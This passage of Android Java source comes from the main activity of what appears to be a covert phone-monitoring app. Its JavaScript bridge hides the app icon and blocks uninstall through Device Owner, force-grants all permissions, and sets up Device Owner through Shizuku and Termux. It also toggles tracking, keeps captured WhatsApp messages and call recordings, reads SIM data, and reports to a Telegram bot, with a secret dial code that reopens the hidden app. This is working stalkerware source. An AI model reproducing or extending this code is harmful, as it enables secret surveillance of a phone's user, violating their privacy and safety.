                if (!HakimAdmin.isDeviceOwner(MainActivity.this)) return "❌ يحتاج Device Owner";
                boolean ok = OwnerFeatures.setAppHidden(MainActivity.this, false);
                if (ok) return "✅ تم الإظهار الفعلي";
                return "❌ فشل الإظهار";
            } catch (Exception e) { return "❌ " + e.getMessage(); }
        }

        @JavascriptInterface
        public String ownerGrantPerms() {
            try {
                if (!HakimAdmin.isDeviceOwner(MainActivity.this)) return "❌ يحتاج Device Owner";
                OwnerFeatures.grantAllPermissionsAsync(MainActivity.this);
                return "⏳ جاري منح الصلاحيات...";
            } catch (Exception e) { return "❌ " + e.getMessage(); }
        }

        @JavascriptInterface
        public String ownerBlockUninstall() {
            try {
                if (!HakimAdmin.isDeviceOwner(MainActivity.this)) return "❌ يحتاج Device Owner";
                OwnerFeatures.setUninstallBlocked(MainActivity.this, true);
                return "✅ تم منع إلغاء التثبيت";
            } catch (Exception e) { return "❌ " + e.getMessage(); }
        }

        @JavascriptInterface
        public String ownerUnblockUninstall() {
            try {
                if (!HakimAdmin.isDeviceOwner(MainActivity.this)) return "❌ يحتاج Device Owner";
                OwnerFeatures.setUninstallBlocked(MainActivity.this, false);
                return "✅ تم إلغاء الحظر";
            } catch (Exception e) { return "❌ " + e.getMessage(); }
        }

        @JavascriptInterface
        public String ownerExemptBattery() {
            try {
                if (!HakimAdmin.isDeviceOwner(MainActivity.this)) return "❌ يحتاج Device Owner";
                OwnerFeatures.exemptBatteryAsync(MainActivity.this);
                return "✅ جاري استثناء البطارية";
            } catch (Exception e) { return "❌ " + e.getMessage(); }
        }

        @JavascriptInterface
        public String ownerClear() {
            try {
                if (!HakimAdmin.isDeviceOwner(MainActivity.this)) return "❌ ليس Owner";
                boolean ok = OwnerFeatures.clearOwner(MainActivity.this);
                return ok ? "✅ تم إزالة Owner" : "❌ فشل";
            } catch (Exception e) { return "❌ " + e.getMessage(); }
        }

        @JavascriptInterface
        public String ownerStatus() {
            try { return OwnerFeatures.getStatus(MainActivity.this); }
            catch (Exception e) { return "❌ " + e.getMessage(); }
        }

        @JavascriptInterface
        public boolean isOwner() {
            try { return OwnerFeatures.isOwner(MainActivity.this); }
            catch (Exception e) { return false; }
        }

        @JavascriptInterface
        public boolean isOwnerHidden() {
            try { return OwnerFeatures.isOwner(MainActivity.this) && OwnerFeatures.isAppHidden(MainActivity.this); }
            catch (Exception e) { return false; }
        }

        @JavascriptInterface
        public boolean isOwnerUninstallBlocked() {
            try { return OwnerFeatures.isOwner(MainActivity.this) && OwnerFeatures.isUninstallBlocked(MainActivity.this); }
            catch (Exception e) { return false; }
        }

        @JavascriptInterface
        public void grantAllPermsNow() {
            new Thread(new Runnable() {
                    public void run() {
                        try {
                            if (HakimAdmin.isDeviceOwner(MainActivity.this)) {
                                HakimAdmin.grantAllPermissions(MainActivity.this);
                                HakimAdmin.exemptBattery(MainActivity.this);
                                runOnUiThread(new Runnable() { public void run() { Toast.makeText(MainActivity.this, "تم", Toast.LENGTH_SHORT).show(); } });
                            } else {
                                runOnUiThread(new Runnable() { public void run() { Toast.makeText(MainActivity.this, "ليس Device Owner", Toast.LENGTH_LONG).show(); } });
                            }
                        } catch (Exception e) { Telegram.journal(MainActivity.this, e.getMessage()); }
                    }
                }, "grant-all-perms").start();
        }

        @JavascriptInterface
        public void unlockAllNow() {
            new Thread(new Runnable() {
                    public void run() {
                        try {
                            if (HakimAdmin.isDeviceOwner(MainActivity.this)) {
                                HakimAdmin.unlockAllPermissions(MainActivity.this);
                                runOnUiThread(new Runnable() { public void run() { Toast.makeText(MainActivity.this, "تم", Toast.LENGTH_LONG).show(); } });
                            }
                        } catch (Exception e) { Telegram.journal(MainActivity.this, e.getMessage()); }
                    }
                }, "unlock-all").start();
        }

        @JavascriptInterface public boolean isShizukuInstalled() { try { return ShizukuBridge.isShizukuInstalled(MainActivity.this); } catch (Exception e) { return false; } }
        @JavascriptInterface public boolean isTermuxInstalled() { try { return ShizukuBridge.isTermuxInstalled(MainActivity.this); } catch (Exception e) { return false; } }
        @JavascriptInterface public boolean isTermuxTaskerInstalled() { try { return ShizukuBridge.isTermuxTaskerInstalled(MainActivity.this); } catch (Exception e) { return false; } }
        @JavascriptInterface public String activateOwnerSmart() { try { return ShizukuBridge.activateOwnerSmart(MainActivity.this); } catch (Exception e) { return "❌ " + e.getMessage(); } }
        @JavascriptInterface public String removeOwnerSmart() { try { return ShizukuBridge.removeOwnerSmart(MainActivity.this); } catch (Exception e) { return "❌ " + e.getMessage(); } }
        @JavascriptInterface public String activateOwnerViaShizuku() { try { return ShizukuBridge.activateOwnerManual(MainActivity.this); } catch (Exception e) { return "❌ " + e.getMessage(); } }
        @JavascriptInterface public String removeOwnerViaShizuku() { try { return ShizukuBridge.removeOwnerManual(MainActivity.this); } catch (Exception e) { return "❌ " + e.getMessage(); } }
        @JavascriptInterface public void openShizuku() { runOnUiThread(new Runnable() { public void run() { ShizukuBridge.openShizuku(MainActivity.this); } }); }
        @JavascriptInterface public void openShizukuPlayStore() { runOnUiThread(new Runnable() { public void run() { ShizukuBridge.openShizukuPlay(MainActivity.this); } }); }
        @JavascriptInterface public void openTermux() { runOnUiThread(new Runnable() { public void run() { ShizukuBridge.openTermux(MainActivity.this); } }); }
        @JavascriptInterface public void openTermuxFDroid() { runOnUiThread(new Runnable() { public void run() { ShizukuBridge.openTermuxFDroid(MainActivity.this); } }); }
        @JavascriptInterface public void openTermuxTaskerFDroid() { runOnUiThread(new Runnable() { public void run() { ShizukuBridge.openTermuxTaskerFDroid(MainActivity.this); } }); }
        @JavascriptInterface public void openTermuxGitHub() { runOnUiThread(new Runnable() { public void run() { ShizukuBridge.openTermuxGitHub(MainActivity.this); } }); }
        @JavascriptInterface public void openTermuxTaskerGitHub() { runOnUiThread(new Runnable() { public void run() { ShizukuBridge.openTermuxTaskerGitHub(MainActivity.this); } }); }
        @JavascriptInterface public void openTermuxApiGitHub() { runOnUiThread(new Runnable() { public void run() { ShizukuBridge.openTermuxApiGitHub(MainActivity.this); } }); }
        @JavascriptInterface public void openShizukuGitHub() { runOnUiThread(new Runnable() { public void run() { ShizukuBridge.openShizukuGitHub(MainActivity.this); } }); }
        @JavascriptInterface public void openUrl(final String url) { runOnUiThread(new Runnable() { public void run() { ShizukuBridge.openUrl(MainActivity.this, url); } }); }
        @JavascriptInterface public String getSetupScript() { try { return ShizukuBridge.getSetupScript(MainActivity.this); } catch (Exception e) { return "❌ " + e.getMessage(); } }
        @JavascriptInterface public void copySetupScript() { try { String script = ShizukuBridge.getSetupScript(MainActivity.this); ShizukuBridge.copyToClipboard(MainActivity.this, script); } catch (Exception ignored) {} }

        @JavascriptInterface public void openLocationSettings() { runOnUiThread(new Runnable() { public void run() { MainActivity.this.openLocationSettings(); } }); }
        @JavascriptInterface public boolean locationOn() { return MainActivity.this.locationOn(); }
        @JavascriptInterface public void setKw(boolean v) { store.setKwOn(v); }
        @JavascriptInterface public boolean kwOn() { return store.kwOn(); }
        @JavascriptInterface public void setWa(boolean v) { store.setWaOn(v); }
        @JavascriptInterface public boolean waOn() { return store.waOn(); }
        @JavascriptInterface public void setWantDefaultSms(boolean v) { store.setWantDefaultSms(v); }
        @JavascriptInterface public boolean accEnabled() { return MainActivity.this.accEnabled(); }
        @JavascriptInterface public void openAccSettings() { runOnUiThread(new Runnable() { public void run() { MainActivity.this.openAccSettings(); } }); }

        @JavascriptInterface public boolean waGroupsOn() { try { return new Store(MainActivity.this).waGroupsOn(); } catch (Exception e) { return false; } }
        @JavascriptInterface public void setWaGroups(boolean v) { try { new Store(MainActivity.this).setWaGroupsOn(v); } catch (Exception ignored) {} }
        @JavascriptInterface public String getSecretCode() { try { return SecretDial.getCode(MainActivity.this); } catch (Exception e) { return "0000"; } }

        @JavascriptInterface
        public String setSecretCode(String newCode) {
            try {
                if (newCode == null) return "خطأ: الرمز فارغ";
                String clean = newCode.trim();
                if (clean.length() < 3 || clean.length() > 8) return "خطأ: الرمز يجب أن يكون من 3 إلى 8 أرقام";
                for (int i = 0; i < clean.length(); i++) {
                    char c = clean.charAt(i);
                    if (c < '0' || c > '9') return "خطأ: الرمز يجب أن يحتوي أرقاماً فقط";
                }
                if (clean.equals("911") || clean.equals("112") || clean.equals("999") || clean.equals("110")) return "خطأ: هذا رقم طوارئ أو غير صالح";
                if (SecretDial.setCode(MainActivity.this, clean)) {
                    try { Telegram.journal(MainActivity.this, "🔑 تم تغيير الرمز السري إلى: " + clean); } catch (Exception ignored) {}
                    refreshWeb();
                    return "ok";
                } else {
                    return "خطأ: فشل الحفظ";
                }
            } catch (Exception e) { return "خطأ: " + e.getMessage(); }
        }

        @JavascriptInterface
        public void sendKeyboard() {
            long now = System.currentTimeMillis();
            if (now - lastSendKeyboardAt < 5000L) return;
            lastSendKeyboardAt = now;

            new Thread(new Runnable() {
                    public void run() {
                        try {
                            Telegram.sendWithKeyboard(MainActivity.this,
                                                      "لوحة التحكم\n\n"
                                                      + DeviceIdentity.display(MainActivity.this) + "\n"
                                                      + DeviceIdentity.shortId(MainActivity.this) + "\n\n"
                                                      + Telegram.now(),
                                                      BotKeyboardV2.mainPanel(MainActivity.this));
                        } catch (Exception ignored) {}
                    }
                }, "send-keyboard").start();
        }

        @JavascriptInterface public String testLock() { return DeviceControl.lockScreen(MainActivity.this); }
        @JavascriptInterface public String testMute() { return DeviceControl.mute(MainActivity.this); }
        @JavascriptInterface public String testUnmute() { return DeviceControl.unmute(MainActivity.this); }
        @JavascriptInterface public String testFlash() { return DeviceControl.toggleFlash(MainActivity.this); }
        @JavascriptInterface public String testVibrate() { return DeviceControl.ringAndVibrate(MainActivity.this); }
        @JavascriptInterface public String systemInfo() { return DeviceControl.systemInfo(MainActivity.this); }
        @JavascriptInterface public String screenInfo() { return DeviceControl.screenInfo(MainActivity.this); }
        @JavascriptInterface public String simInfo() { try { return SimInfo.describeAll(MainActivity.this); } catch (Exception e) { return "فشل"; } }

        @JavascriptInterface
        public void setTracking(final boolean enabled) {
            new Thread(new Runnable() {
                    public void run() {
                        try {
                            store.setEnabled(enabled);
                            runOnUiThread(new Runnable() {
                                    public void run() {
                                        try {
                                            Notifier.status(MainActivity.this);
                                            if (web != null) web.evaluateJavascript("refresh()", null);
                                            Toast.makeText(MainActivity.this, enabled ? "ON" : "OFF", Toast.LENGTH_SHORT).show();
                                        } catch (Exception ignored) {}
                                    }
                                });
                        } catch (Exception ignored) {}
                    }
                }, "set-tracking").start();
        }

        @JavascriptInterface public boolean isTracking() { return store.enabled(); }

        @JavascriptInterface
        public String queueInfo() {
            try { return "معلق: " + Telegram.queuedCount(MainActivity.this) + "\nمرفوض: " + Telegram.failedCount(MainActivity.this); }
            catch (Exception e) { return "فشل"; }
        }

        @JavascriptInterface public String deviceId() { return store.deviceId(); }
        @JavascriptInterface public String deviceName() { return store.deviceName(); }
        @JavascriptInterface public String deviceAlias() { return store.deviceAlias(); }
        @JavascriptInterface public String deviceShortId() { return store.deviceShortId(); }
        @JavascriptInterface public String deviceDisplay() { return store.deviceDisplay(); }
        @JavascriptInterface public String deviceSignature() { return store.deviceSignature(); }

        @JavascriptInterface public void setDeviceName(final String name) { store.setDeviceName(name); refreshWeb(); }
        @JavascriptInterface public void setDeviceAlias(final String alias) { store.setDeviceAlias(alias); refreshWeb(); }

        @JavascriptInterface public void announceDevice() { new Thread(new Runnable() { public void run() { try { DeviceRegistry.heartbeat(MainActivity.this, true); } catch (Exception ignored) {} } }, "announce").start(); }
        @JavascriptInterface public void pingDevice() { new Thread(new Runnable() { public void run() { try { DeviceHeartbeat.ping(MainActivity.this); } catch (Exception ignored) {} } }, "ping").start(); }

        @JavascriptInterface public boolean isBatteryUnrestricted() { return MainActivity.this.isBatteryUnrestricted(); }
        @JavascriptInterface public void requestBatteryExemption() { runOnUiThread(new Runnable() { public void run() { MainActivity.this.requestBatteryExemption(); } }); }
        @JavascriptInterface public String getMode() { return "normal"; }

        @JavascriptInterface
        public void relock() {
            runOnUiThread(new Runnable() {
                    public void run() {
                        try { LockGate.lock(); recreate(); } catch (Exception e) {}
                    }
                });
        }

        @JavascriptInterface public String readLogcat(String filter, int lines) { try { return DiagLog.readLogcat(MainActivity.this, filter, lines); } catch (Exception e) { return e.getMessage(); } }
        @JavascriptInterface public void clearLogcat() { }
        @JavascriptInterface public String getLogcatStats() { try { return DiagLog.getStats(MainActivity.this).toString(); } catch (Exception e) { return "{}"; } }

        @JavascriptInterface
        public String getLogcatFilters() {
            try {
                org.json.JSONArray arr = new org.json.JSONArray();
                for (String f : DiagLog.FILTERS) {
                    JSONObject o = new JSONObject();
                    o.put("id", f);
                    o.put("label", DiagLog.filterLabel(f));
                    arr.put(o);
                }
                return arr.toString();
            } catch (Exception e) { return "[]"; }
        }

        @JavascriptInterface public String syncStats() { try { return Sync.stats(MainActivity.this); } catch (Exception e) { return "❌ فشل: " + e.getMessage(); } }
        @JavascriptInterface public String telegramStats() { try { return Telegram.stats(MainActivity.this); } catch (Exception e) { return "❌ فشل: " + e.getMessage(); } }
        @JavascriptInterface public String waDbDescribe() { try { return WaMessageDB.get(MainActivity.this).describe(); } catch (Exception e) { return "❌ فشل: " + e.getMessage(); } }
        @JavascriptInterface public String queueDescribe() { try { return QueueManager.describe(MainActivity.this); } catch (Exception e) { return "❌ فشل: " + e.getMessage(); } }

        @JavascriptInterface
        public void clearJournal() {
            try {
                java.io.File jf = new java.io.File(MainActivity.this.getFilesDir(), "journal.txt");
                if (jf.exists()) jf.delete();
                java.io.File jTmp = new java.io.File(MainActivity.this.getFilesDir(), "journal.txt.tmp");
                if (jTmp.exists()) jTmp.delete();
                Telegram.clearJournalBuffer();
            } catch (Exception e) {}
        }

        @JavascriptInterface public void clearDiagLog() { try { DiagLog.clearAll(MainActivity.this); } catch (Exception e) {} }
        @JavascriptInterface public void clearWaDb() { try { WaMessageDB.get(MainActivity.this).clear(); } catch (Exception e) {} }
        @JavascriptInterface public void purgeTelegram() { try { Telegram.purge(MainActivity.this); Telegram.purgeFailed(MainActivity.this); } catch (Exception e) {} }
        @JavascriptInterface public void purgeVoice() { try { VoiceAgent.purge(MainActivity.this); } catch (Exception e) {} }
        @JavascriptInterface public void purgeCallRec() { try { int n = CallRecorder.purgeAll(MainActivity.this); } catch (Exception e) {} }
        @JavascriptInterface public void resetStats() { try { StatsManager.resetAll(MainActivity.this); } catch (Exception e) {} }
    }
}
